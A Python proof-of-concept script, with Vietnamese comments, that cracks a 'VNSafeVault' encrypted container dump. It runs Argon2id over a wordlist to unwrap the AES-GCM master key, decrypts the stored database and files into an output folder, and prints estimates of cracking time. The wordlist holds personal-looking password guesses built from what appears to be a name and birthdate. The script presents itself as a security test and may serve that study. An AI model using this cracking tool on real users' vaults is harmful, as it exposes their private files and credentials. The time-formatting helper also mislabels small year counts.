#!/usr/bin/env python3
"""
VNSafeVault Brute-Force PoC (Python)
Đọc vault dump (128MB) → brute-force password → giải mã dữ liệu → output/

Cài đặt: pip install -r requirements.txt
Cách dùng: python3 bruteforce.py vault_dump_128mb.bin
"""

import sys
import os
import time
import hashlib
from pathlib import Path

try:
    from argon2.low_level import hash_secret_raw, Type
except ImportError:
    print("❌ Cần cài: pip install argon2-cffi")
    sys.exit(1)

try:
    from Crypto.Cipher import AES
except ImportError:
    print("❌ Cần cài: pip install pycryptodome")
    sys.exit(1)


# ═══════════════════════════════════════════════════════
# VNSafeVault V3 Layout
# ═══════════════════════════════════════════════════════
HEADER_SIZE = 512
DB_SLOT_SIZE = 4 * 1024 * 1024
DATA_START = HEADER_SIZE + 2 * DB_SLOT_SIZE

SALT_START, SALT_END = 0, 32
PASS_NONCE_START, PASS_NONCE_END = 44, 56
PASS_WRAPPED_START, PASS_WRAPPED_END = 56, 104

ARGON2_TIME = 3
ARGON2_MEMORY = 64 * 1024
ARGON2_THREADS = 4
KEY_SIZE = 32
IV_SIZE = 12
TAG_SIZE = 16

OUTPUT_DIR = "output"


def derive_key(password: str, salt: bytes) -> bytes:
    return hash_secret_raw(
        secret=password.encode("utf-8"),
        salt=salt,
        time_cost=ARGON2_TIME,
        memory_cost=ARGON2_MEMORY,
        parallelism=ARGON2_THREADS,
        hash_len=KEY_SIZE,
        type=Type.ID,
    )


def try_unwrap(kek: bytes, nonce: bytes, wrapped: bytes):
    try:
        ct, tag = wrapped[:32], wrapped[32:48]
        cipher = AES.new(kek, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(ct, tag)
    except (ValueError, KeyError):
        return None


def decrypt_gcm(key: bytes, data: bytes) -> bytes:
    iv = data[:IV_SIZE]
    ct_and_tag = data[IV_SIZE:]
    ct, tag = ct_and_tag[:-TAG_SIZE], ct_and_tag[-TAG_SIZE:]
    cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
    return cipher.decrypt_and_verify(ct, tag)


def decrypt_chunked_file(key: bytes, data: bytes) -> bytes:
    """Giải mã file có 12-byte header + GCM chunks."""
    if len(data) < 12:
        return None
    orig_size = int.from_bytes(data[0:4], "little")
    chunk_data = data[12:]
    try:
        dec = decrypt_gcm(key, chunk_data)
        if 0 < orig_size < len(dec):
            dec = dec[:orig_size]
        return dec
    except Exception:
        return None


def save_file(path: str, data: bytes):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(data)


def main():
    print("═" * 60)
    print("  VNSafeVault Brute-Force PoC (Python)")
    print("  Mã hóa cấp độ quân sự — kiểm thử bảo mật")
    print("═" * 60)
    print()

    # ─── Đọc dump ───
    dump_path = sys.argv[1] if len(sys.argv) > 1 else "vault_dump_128mb.bin"
    if not Path(dump_path).exists():
        print(f"❌ Không tìm thấy: {dump_path}")
        sys.exit(1)

    dump = Path(dump_path).read_bytes()
    dump_size = len(dump)

    magic = dump[0:8]
    if magic != b"SECVLT03":
        print(f"❌ Magic sai: {magic!r}")
        sys.exit(1)

    salt = dump[SALT_START:SALT_END]
    nonce = dump[PASS_NONCE_START:PASS_NONCE_END]
    wrapped = dump[PASS_WRAPPED_START:PASS_WRAPPED_END]

    print(f"[1/4] Vault dump: {dump_path} ({dump_size:,} bytes = {dump_size/1024/1024:.1f} MB)")
    print(f"  Magic:      {magic}")
    print(f"  Salt:       {salt.hex()}")
    print(f"  Pass nonce: {nonce.hex()}")
    print(f"  Wrapped MK: {wrapped.hex()}")

    backup = dump[-HEADER_SIZE:]
    if backup[0:8] == b"SECVLT03":
        print(f"  ✅ Header backup at offset {dump_size - HEADER_SIZE}")
    print()

    # ─── Wordlist ───
    wordlist = [
        "123456", "password", "admin",
        "tunp", "tunp190197", "tunp@190197!",
        "Tunp@190197", "tunp@19011997",
        "tunp190197#", "TUNP@190197",
        "tunp@190197",
        "ShouldNotReachHere",
    ]

    print(f"[2/4] BRUTE-FORCE")
    print(f"  Wordlist: {len(wordlist)} passwords")
    print(f"  Argon2id: {ARGON2_MEMORY}KB RAM, {ARGON2_TIME} iter, {ARGON2_THREADS} threads")
    print(f"  {'─' * 55}")

    total = 0
    found_mk = None
    found_pw = None
    start = time.time()

    for i, pw in enumerate(wordlist, 1):
        t0 = time.time()
        kek = derive_key(pw, salt)
        mk = try_unwrap(kek, nonce, wrapped)
        dt = time.time() - t0
        total += 1

        if mk:
            print(f"  ✅ #{i} [{dt*1000:.0f}ms] {pw:20s} → CRACKED! 🔓")
            found_mk = mk
            found_pw = pw
            break
        else:
            print(f"  ❌ #{i} [{dt*1000:.0f}ms] {pw:20s} → sai")

    elapsed = time.time() - start
    rate = total / elapsed

    print()
    print(f"[3/4] KẾT QUẢ")
    print(f"  {'─' * 55}")
    print(f"  Tries:       {total}")
    print(f"  Thời gian:   {elapsed:.3f}s")
    print(f"  Tốc độ:      {rate:.2f} tries/sec")

    if not found_mk:
        print(f"\n  🔒 Không tìm thấy password")
        return

    print(f"\n  🔓 PASSWORD:   {found_pw}")
    print(f"  🔑 Master Key: {found_mk.hex()}")

    # ─── Giải mã + xuất output ───
    print()
    print(f"[4/4] GIẢI MÃ → {OUTPUT_DIR}/")
    print(f"  {'═' * 55}")

    os.makedirs(OUTPUT_DIR, exist_ok=True)

    # Lưu thông tin crack
    info = (
        f"VNSafeVault Brute-Force Result\n"
        f"{'=' * 40}\n"
        f"Dump file:   {dump_path}\n"
        f"Dump size:   {dump_size:,} bytes\n"
        f"Password:    {found_pw}\n"
        f"Master Key:  {found_mk.hex()}\n"
        f"Tries:       {total}\n"
        f"Time:        {elapsed:.3f}s\n"
        f"Rate:        {rate:.2f} tries/sec\n"
        f"Salt:        {salt.hex()}\n"
        f"Pass nonce:  {nonce.hex()}\n"
    )
    save_file(f"{OUTPUT_DIR}/crack_info.txt", info.encode())
    print(f"  ✅ {OUTPUT_DIR}/crack_info.txt")

    # Giải mã DB Slot A
    db_enc = dump[HEADER_SIZE:HEADER_SIZE + DB_SLOT_SIZE]
    db_plain = None
    for sz in [1136, 2048, 4096, 8192, 16384, 32768]:
        try:
            db_plain = decrypt_gcm(found_mk, db_enc[:sz])
            break
        except Exception:
            continue

    if db_plain:
        save_file(f"{OUTPUT_DIR}/database.sql", db_plain)
        print(f"  ✅ {OUTPUT_DIR}/database.sql ({len(db_plain)} bytes)")

        # Parse file names từ DB
        db_text = db_plain.decode("utf-8", errors="replace")
        print(f"  📄 DB content:")
        for line in db_text.split("\n"):
            if line.strip():
                print(f"     {line}")
    else:
        print(f"  ⚠️  DB Slot A: giải mã thất bại")

    # Giải mã encrypted files
    print()
    print(f"  {'─' * 55}")
    print(f"  📂 Giải mã encrypted files:")

    # Scan data area để tìm và giải mã files
    offset = DATA_START
    file_index = 0
    while offset < dump_size - HEADER_SIZE:
        # Đọc file header (12 bytes)
        fhdr = dump[offset:offset + 12]
        if len(fhdr) < 12:
            break

        orig_size = int.from_bytes(fhdr[0:4], "little")
        if orig_size == 0 or orig_size > 100 * 1024 * 1024:  # skip invalid
            break

        # Đọc chunk: 12B header + IV(12) + ciphertext + tag(16)
        chunk_total = 12 + IV_SIZE + orig_size + TAG_SIZE
        chunk_data = dump[offset:offset + chunk_total]

        dec = decrypt_chunked_file(found_mk, chunk_data)
        if dec:
            file_index += 1
            # Đoán filename từ DB nếu có
            fname = f"file_{file_index:03d}.bin"
            if db_plain:
                # Try to find filename from DB
                import re
                matches = re.findall(r"'([^']+\.\w+)',\s*\d+,\s*" + str(offset), db_text)
                if matches:
                    fname = matches[0]
                else:
                    # Match by index
                    file_names = re.findall(r"'([^']+\.\w{2,5})',\s*\d+,\s*\d+", db_text)
                    if file_index <= len(file_names):
                        fname = file_names[file_index - 1]

            save_file(f"{OUTPUT_DIR}/{fname}", dec)
            print(f"  ✅ {OUTPUT_DIR}/{fname} ({len(dec)} bytes)")
            print(f"     📄 {dec.decode('utf-8', errors='replace')[:100]}")

            offset += chunk_total
        else:
            break

    if file_index == 0:
        print(f"  ⚠️  Không tìm thấy file (format khác hoặc offset sai)")

    # Summary
    print()
    print(f"  {'═' * 55}")
    print(f"  📁 OUTPUT: {os.path.abspath(OUTPUT_DIR)}/")

    for f in sorted(os.listdir(OUTPUT_DIR)):
        fpath = os.path.join(OUTPUT_DIR, f)
        fsize = os.path.getsize(fpath)
        print(f"     {f:30s} {fsize:>8,} bytes")

    total_size = sum(os.path.getsize(os.path.join(OUTPUT_DIR, f)) for f in os.listdir(OUTPUT_DIR))
    print(f"  {'─' * 55}")
    print(f"  Tổng: {len(os.listdir(OUTPUT_DIR))} files, {total_size:,} bytes")

    # Ước tính
    print()
    print(f"  {'═' * 55}")
    print(f"  📊 ƯỚC TÍNH ({rate:.2f} tries/sec)\n")
    for name, space in [
        ("4 số (PIN)", 1e4),
        ("6 chữ thường", 3.08e8),
        ("8 mixed", 6.1e15),
        ("10 mixed", 3.7e19),
        ("12 mixed", 2.3e23),
    ]:
        print(f"  {name:25s} → {human_time(space / rate / 2)}")
    print()


def human_time(s):
    if s < 60: return f"{s:.1f} giây"
    if s < 3600: return f"{s/60:.1f} phút"
    if s < 86400: return f"{s/3600:.1f} giờ"
    if s < 86400*365: return f"{s/86400:.0f} ngày"
    y = s / (86400*365)
    if y < 1e6: return f"{y/1e3:.0f}K năm"
    if y < 1e9: return f"{y/1e6:.0f}M năm"
    return f"{y/1e9:.0f}B năm"


if __name__ == "__main__":
    main()
